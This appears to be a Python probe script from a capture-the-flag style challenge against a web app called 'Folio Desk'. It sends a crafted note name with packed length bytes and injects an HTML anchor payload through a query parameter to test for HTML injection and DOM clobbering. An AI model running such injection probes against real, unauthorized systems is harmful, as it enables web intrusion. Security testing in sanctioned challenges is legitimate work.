#!/usr/bin/env python3
from __future__ import annotations

import json
import re
import ssl
import struct
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = "https://nhnc-whale.whale-tw.com"
CTX = ssl.create_default_context()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=CTX))


def req(url: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=12) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(1_000_000)


class TagCollector(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.tags: list[dict] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.tags.append({"tag": tag, "attrs": {k: v for k, v in attrs}, "pos": self.getpos()})


def create_note() -> str | None:
    target_len = 0x1800
    name = b"''''" + struct.pack("<H", target_len)
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=codex08-remote-dom",
        ]
    )
    status, headers, response = req(
        BASE + "/draft.php",
        body,
        {"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex08-dom-probe"},
    )
    loc = headers.get("Location", "")
    if status == 303 and re.search(r"id=[a-f0-9]{32}", loc):
        return loc
    return None


def main() -> int:
    root_status, root_headers, root_body = req(BASE + "/", headers={"User-Agent": "codex08-dom-probe"})
    root_text = root_body.decode("utf-8", "replace")
    app_exposed = "Folio Desk" in root_text and "/draft.php" in root_text
    report = {
        "base": BASE,
        "root_status": root_status,
        "root_csp": root_headers.get("Content-Security-Policy", ""),
        "root_server": root_headers.get("Server", ""),
        "root_title_hint": re.findall(r"<title>(.*?)</title>", root_text, re.I | re.S)[:3],
        "app_exposed": app_exposed,
        "note_location": None,
        "view_status": None,
        "view_csp": "",
        "literal_anchor_landed": False,
        "escaped_anchor_seen": False,
        "script_tag_count": None,
        "interesting_tags": [],
        "body_window": "",
        "note": "",
    }

    if app_exposed:
        loc = create_note()
        report["note_location"] = loc
        if loc:
            payload = '<a id="codex08RemoteLink" name="codex08RemoteLink" href="/drop.php?slot=codex08-remote-anchor">x</a>'
            view_url = BASE + loc + "&" + urllib.parse.urlencode({"carry": payload})
            status, headers, body = req(view_url, headers={"User-Agent": "codex08-dom-probe"})
            text = body.decode("utf-8", "replace")
            parser = TagCollector()
            parser.feed(text)
            report.update(
                {
                    "view_status": status,
                    "view_csp": headers.get("Content-Security-Policy", ""),
                    "literal_anchor_landed": '<a id="codex08RemoteLink"' in text,
                    "escaped_anchor_seen": "&lt;a id=&quot;codex08RemoteLink" in text or "&lt;a id=\"codex08RemoteLink" in text,
                    "script_tag_count": len(re.findall(r"<script\b", text, re.I)),
                    "interesting_tags": [
                        t
                        for t in parser.tags
                        if t["tag"] in {"script", "a", "form", "input", "iframe", "object"}
                        or any((v or "").startswith("codex08Remote") for v in t["attrs"].values())
                    ][:40],
                    "body_window": text[text.find("codex08Remote") - 220 : text.find("codex08Remote") + 650]
                    if "codex08Remote" in text
                    else text[:900],
                }
            )
    else:
        report["note"] = "Remote root did not expose the Folio app directly; no instancer-start action was taken by this probe."

    (ROOT / "04_remote_dom_surface_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = [
        "# remote DOM surface probe",
        f"root_status={report['root_status']}",
        f"app_exposed={report['app_exposed']}",
        f"root_title_hint={report['root_title_hint']}",
        f"note_location={report['note_location']}",
        f"view_status={report['view_status']}",
        f"literal_anchor_landed={report['literal_anchor_landed']}",
        f"escaped_anchor_seen={report['escaped_anchor_seen']}",
        f"script_tag_count={report['script_tag_count']}",
        f"note={report['note']}",
    ]
    (ROOT / "04_remote_dom_surface_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
